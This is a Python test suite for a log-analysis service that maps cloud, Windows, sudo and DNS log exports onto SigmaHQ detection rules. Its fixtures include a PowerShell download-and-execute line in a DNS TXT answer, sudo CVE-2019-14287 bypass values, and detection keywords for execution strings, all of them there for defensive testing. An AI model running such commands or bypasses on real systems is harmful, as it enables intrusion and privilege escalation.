"""Rules whose log source we read but whose field names no real row carried (2026-10-21
field audit: 58 SigmaHQ rules, 1 critical / 16 high). Each export has the fact under
another name. Rule bodies are SigmaHQ's; rows are the exports' real shapes.
"""
import json
import os
import sys
import unittest
from unittest import mock

for _p in (os.path.dirname(os.path.abspath(__file__)),
           os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import external_logs as X, sigma_eval as S  # noqa: E402


def r(title, logsource, detection, level="high"):
    return S.compile_rule({"title": title, "id": title, "level": level, "logsource": logsource,
                           "detection": detection})


PIM = r("PIM Approvals And Deny Elevation", {"product": "azure", "service": "auditlogs"},
        {"selection": {"properties.message": "Request Approved/Denied"}, "condition": "selection"})
REIDENTIFY = r("Google Cloud Re-identifies Sensitive Information", {"product": "gcp", "service": "gcp.audit"},
               {"selection": {"gcp.audit.method_name": "projects.content.reidentify"}, "condition": "selection"},
               "medium")
BREAKGLASS = r("Google Cloud Kubernetes Admission Controller Break Glass", {"product": "gcp", "service": "gcp.audit"},
               {"selection": {"data.protoPayload.resource.type": "k8s_cluster",
                              "data.protoPayload.logName": ["cloudaudit.googleapis.com/activity",
                                                            "cloudaudit.googleapis.com%2Factivity"],
                              "data.protoPayload.methodName": "io.k8s.core.v1.pods.create"},
                "keywords": ["image-policy.k8s.io/break-glass"], "condition": "selection and keywords"}, "medium")
GWS_ADMIN = r("Google Workspace User Granted Admin Privileges", {"product": "gcp", "service": "google_workspace.admin"},
              {"selection": {"eventService": "admin.googleapis.com",
                             "eventName": ["GRANT_DELEGATED_ADMIN_PRIVILEGES", "GRANT_ADMIN_PRIVILEGE"]},
               "condition": "selection"}, "medium")
GWS_MFA = r("Google Workspace MFA Disabled", {"product": "gcp", "service": "google_workspace.admin"},
            {"selection_base": {"eventService": "admin.googleapis.com",
                                "eventName": ["ENFORCE_STRONG_AUTHENTICATION", "ALLOW_STRONG_AUTHENTICATION"]},
             "selection_eventValue": {"new_value": "false"}, "condition": "all of selection*"}, "medium")
TRANSPORT = r("Failed MSExchange Transport Agent Installation", {"product": "windows", "service": "msexchange-management"},
              {"selection": {"EventID": 6, "Data|contains": "Install-TransportAgent"}, "condition": "selection"})
RULES = [PIM, REIDENTIFY, BREAKGLASS, GWS_ADMIN, GWS_MFA, TRANSPORT]


def titles(text):
    _fmt, rows, left = X.read(text)
    return sorted({h["title"] for row in rows for h in S.evaluate(X.sigma_event(row), RULES)})


class EntraAudit(unittest.TestCase):
    ROW = {"time": "2026-10-21T08:00:00Z", "resourceId": "/tenants/t1/providers/Microsoft.aadiam",
           "operationName": "Request Approved/Denied", "category": "AuditLogs", "resultType": "",
           "properties": {"id": "PIM_1", "category": "RoleManagement", "result": "success",
                          "activityDisplayName": "Request Approved/Denied", "loggedByService": "PIM",
                          "initiatedBy": {"user": {"userPrincipalName": "admin@corp.example"}}}}

    def test_the_activity_name_is_properties_message(self):
        self.assertEqual(["PIM Approvals And Deny Elevation"], titles(json.dumps(self.ROW)))
        other = {**self.ROW, "operationName": "Add user",
                 "properties": {**self.ROW["properties"], "activityDisplayName": "Add user"}}
        self.assertEqual([], titles(json.dumps(other)))


class GcpAudit(unittest.TestCase):
    def row(self, method, log="cloudaudit.googleapis.com%2Factivity", rtype="dlp_project", extra=None):
        return {"insertId": "x", "logName": f"projects/p1/logs/{log}", "receiveTimestamp": "2026-10-21T08:00:00Z",
                "resource": {"type": rtype, "labels": {"project_id": "p1"}}, "timestamp": "2026-10-21T08:00:00Z",
                "protoPayload": {"@type": "type.googleapis.com/google.cloud.audit.AuditLog", "methodName": method,
                                 "serviceName": "dlp.googleapis.com",
                                 "authenticationInfo": {"principalEmail": "x@corp.example"}, **(extra or {})}}

    def test_method_name_under_elastics_name(self):
        self.assertEqual(["Google Cloud Re-identifies Sensitive Information"],
                         titles(json.dumps(self.row("projects.content.reidentify"))))
        self.assertEqual([], titles(json.dumps(self.row("projects.content.inspect"))))

    def test_the_pubsub_wrapping_names(self):
        # data.protoPayload.x -> protoPayload.x, else the top-level x (logName, resource.type).
        # (The rule's keyword is an annotation KEY; keywords read values only -- not changed.)
        _f, rows, _l = X.read(json.dumps(self.row("io.k8s.core.v1.pods.create", rtype="k8s_cluster")))
        ev = S.Event(X.sigma_event(rows[0]))
        self.assertEqual(("k8s_cluster", "projects/p1/logs/cloudaudit.googleapis.com%2Factivity",
                          "io.k8s.core.v1.pods.create"),
                         (ev.get("data.protoPayload.resource.type"), ev.get("data.protoPayload.logName"),
                          ev.get("data.protoPayload.methodName")))


    def test_a_controllers_calls_are_no_connections_to_a_site(self):
        at = lambda i: f"2026-10-21T{8 + i // 360:02}:{i // 6 % 60:02}:{i % 6 * 10:02}Z"
        rows = [{**self.row("io.k8s.batch.v1.jobs.create", rtype="k8s_cluster", extra={
            "requestMetadata": {"callerIp": "10.0.0.5"}, "authorizationInfo": [{"permission": "io.k8s.batch.v1.jobs.create"}],
            "request": {"metadata": {"name": "nightly-1"}, "spec": {"hostname": "web"}}}),
            "timestamp": at(i), "operation": {"producer": "k8s.io", "id": str(i)}} for i in range(400)]
        for r in rows:
            r["resource"]["labels"]["location"] = "us-east1"
            r["protoPayload"]["serviceName"] = "k8s.io"
        for rust in "01":
            with self.subTest(rust=rust), mock.patch.dict(os.environ, INTACT_FUSION_RUST=rust):
                got, s = X._read_piece("", "", "\n".join(map(json.dumps, rows)), lambda *a: None, use_model=False, known={})
                got = got if isinstance(got, list) else json.loads("[" + got.block(0, 0, 1000)[0] + "]")
                self.assertEqual(400, len(got))            # no "Beaconing" row
                n = got[0]["n"]
                self.assertEqual(("io.k8s.batch.v1.jobs.create", "10.0.0.5", "x@corp.example", None, None, None),
                                 tuple(n.get(k) for k in ("rule", "src_ip", "user", "host", "domain", "domains")))


class WorkspaceAdmin(unittest.TestCase):
    def row(self, name, params):
        return {"kind": "admin#reports#activity",
                "id": {"time": "2026-10-21T08:00:00Z", "applicationName": "admin", "customerId": "c"},
                "actor": {"email": "evil@corp.example"}, "ipAddress": "203.0.113.9",
                "events": [{"type": "x", "name": name, "parameters": params}]}

    def test_admin_rules_read_the_reports_api(self):
        self.assertEqual(["Google Workspace User Granted Admin Privileges"], titles(json.dumps(
            self.row("GRANT_ADMIN_PRIVILEGE", [{"name": "USER_EMAIL", "value": "bob@corp.example"}]))))
        self.assertEqual(["Google Workspace MFA Disabled"], titles(json.dumps(
            self.row("ENFORCE_STRONG_AUTHENTICATION", [{"name": "NEW_VALUE", "value": "false"}]))))
        self.assertEqual([], titles(json.dumps(
            self.row("ENFORCE_STRONG_AUTHENTICATION", [{"name": "NEW_VALUE", "value": "true"}]))))


class SplunkWindowsText(unittest.TestCase):
    TEXT = """11/21/2022 08:08:51 PM
LogName=MSExchange Management
EventCode=6
SourceName=MSExchange CmdletLogs
ComputerName=exch01.corp.local
Message=Cmdlet failed. Cmdlet Install-TransportAgent, parameters -Name "x" -TransportAgentFactory "a.b" -AssemblyPath "C:\\\\x.dll".
"""

    def test_event_id_and_data_from_eventcode_and_message(self):
        self.assertEqual(["Failed MSExchange Transport Agent Installation"], titles(self.TEXT))
        self.assertEqual([], titles(self.TEXT.replace("EventCode=6", "EventCode=1")))



SUDO = r("Sudo Privilege Escalation CVE-2019-14287 - Builtin", {"product": "linux", "service": "sudo"},
         {"selection_user": {"USER": ["#-*", "#*4294967295"]}, "condition": "selection_user"}, "critical")
TXT = r("DNS TXT Answer with Possible Execution Strings", {"category": "dns"},
        {"selection": {"record_type": "TXT", "answer|contains": ["IEX", "Invoke-Expression", "cmd.exe"]},
         "condition": "selection"})


class SudoLine(unittest.TestCase):
    LINE = "Oct 21 08:00:05 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER={u} ; COMMAND=/bin/bash"

    def fired(self, text):
        _fmt, rows, left = X.read(text)
        rows = [X.sigma_event(r) for r in rows] or [X.sigma_event(r["raw"]) for r in X.indicator_rows(left or
                                                                                                   text.splitlines())]
        return [h["title"] for ev in rows for h in S.evaluate(ev, [SUDO])]

    def test_user_minus_one_in_a_mixed_auth_log(self):
        text = ("Oct 21 08:00:01 web1 sshd[812]: Accepted publickey for alice from 10.0.0.5 port 51234 ssh2\n"
                + self.LINE.format(u="#-1") + "\n" + self.LINE.format(u="root") + "\n")
        self.assertEqual(["Sudo Privilege Escalation CVE-2019-14287 - Builtin"], self.fired(text))

    def test_a_file_of_sudo_lines_only(self):
        self.assertEqual(1, len(self.fired(self.LINE.format(u="#4294967295"))))
        self.assertEqual([], self.fired(self.LINE.format(u="root")))


class DnsAnswers(unittest.TestCase):
    def zeek(self, qtype, answers):
        return {"_path": "dns", "ts": "2026-10-21T08:00:00Z", "uid": "C1", "id.orig_h": "10.0.0.5",
                "id.orig_p": 50000, "id.resp_h": "198.51.100.53", "id.resp_p": 53, "proto": "udp",
                "query": "x.evil.example", "qtype_name": qtype, "rcode_name": "NOERROR", "answers": answers}

    def test_zeek_txt_answer_with_a_command(self):
        rows = [X.sigma_event(self.zeek("TXT", ["IEX(New-Object Net.WebClient).DownloadString('http://x')"]))]
        self.assertEqual(["DNS TXT Answer with Possible Execution Strings"],
                         [h["title"] for ev in rows for h in S.evaluate(ev, [TXT])])
        self.assertEqual([], S.evaluate(X.sigma_event(self.zeek("A", ["IEX.example"])), [TXT]))


def node_line(prio, **wrap):
    """A line of a Kubernetes node's journal, as Google Cloud Logging exports it."""
    return {"insertId": f"i{prio}", "timestamp": f"2026-12-20T10:00:0{prio}Z", "logName": "projects/proj/logs/kubelet",
            "resource": {"type": "k8s_node", "labels": {"node_name": "node-1"}},
            "jsonPayload": {"MESSAGE": "SyncLoop ADD", "PRIORITY": str(prio), "SYSLOG_IDENTIFIER": "kubelet", "_BOOT_ID": "b", **wrap}}


class JournalLevel(unittest.TestCase):
    """The journal's PRIORITY is a syslog level: 6 is information, no 6 of 10."""

    def alerts(self, rows):
        with mock.patch.dict(os.environ, {"INTACT_FUSION_RUST": os.environ.get("INTACT_FUSION_RUST", "1")}):
            return X._read_piece("c", "r", "\n".join(map(json.dumps, rows)), lambda *a, **k: None, use_model=False)[1]["alerts"]

    def test_everyday_lines_are_no_alerts(self):
        self.assertEqual(0, self.alerts([node_line(p) for p in (6, 6, 5, 6, 3, 6)]))
        self.assertEqual(0, self.alerts([node_line(p) for p in (3, 3, 2, 3)]))

    def test_a_programs_own_level_in_the_wrapper(self):
        rows = [{"timestamp": f"2026-12-20T10:00:0{i}Z", "logName": "projects/proj/logs/stdout", "resource": {"type": "k8s_container"},
                 "jsonPayload": {"level": n, "msg": "request completed"}} for i, n in enumerate((30, 30, 50, 60))]
        self.assertEqual(0, self.alerts(rows))

    def test_the_scale_of_a_product_stays(self):
        for col, vals, v, want in (("Priority", ["1", "3"], "1", "high"), ("jsonPayload.severity_score", ["2", "9"], "9", "critical"),
                                   ("PRIORITY", ["6", "3"], "3", None), ("jsonPayload.PRIORITY", ["6"], "6", None)):
            self.assertEqual(want, X._severity(v, X._sev_scale(col, vals)), col)


class WhatAFileIs(unittest.TestCase):
    """The Log says for each file what it is, or that Intact does not know it."""

    @staticmethod
    def say(rows):
        return X.source_of([{"n": {}, "raw": r} for r in rows])

    def test_the_line_in_the_log(self):
        rules = [S.compile_rule({"title": "t", "id": "t", "level": "high", "logsource": {"product": "kubernetes", "service": "audit"},
                                 "detection": {"s": {"verb": "x"}, "condition": "s"}})]
        with mock.patch.object(S, "load", return_value={"rules": rules}):
            audit = {"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": "1", "verb": "get", "objectRef.resource": "pods"}
            self.assertEqual("Data type found: Kubernetes audit log. 1 detection rule(s) are for this type", self.say([audit]))
            node = {"logName": "projects/p/logs/kubelet", "resource.type": "k8s_node", "jsonPayload.PRIORITY": "6"}
            self.assertEqual('Data type found: Google Cloud Logging, log "kubelet" of k8s_node. No detection rule is for this type. '
                             "Intact examines it with the general checks only", self.say([node]))
            self.assertEqual("Data type not found. Intact examines it with the general checks only", self.say([{"a": "1", "b": "2"}]))
            self.assertEqual("", self.say([]))

    def test_lines_of_text_are_no_product(self):
        rule = S.compile_rule({"title": "t", "id": "t", "level": "high", "logsource": {"product": "cisco", "service": "bgp"},
                               "detection": {"k": ["x"], "condition": "k"}})
        with mock.patch.object(S, "load", return_value={"rules": [rule]}):
            self.assertEqual("Data type not found. The file has lines of text. 1 detection rule(s) for lines of text examine it",
                             self.say([{"line": 1, "text": "service started"}]))


if __name__ == "__main__":
    unittest.main()
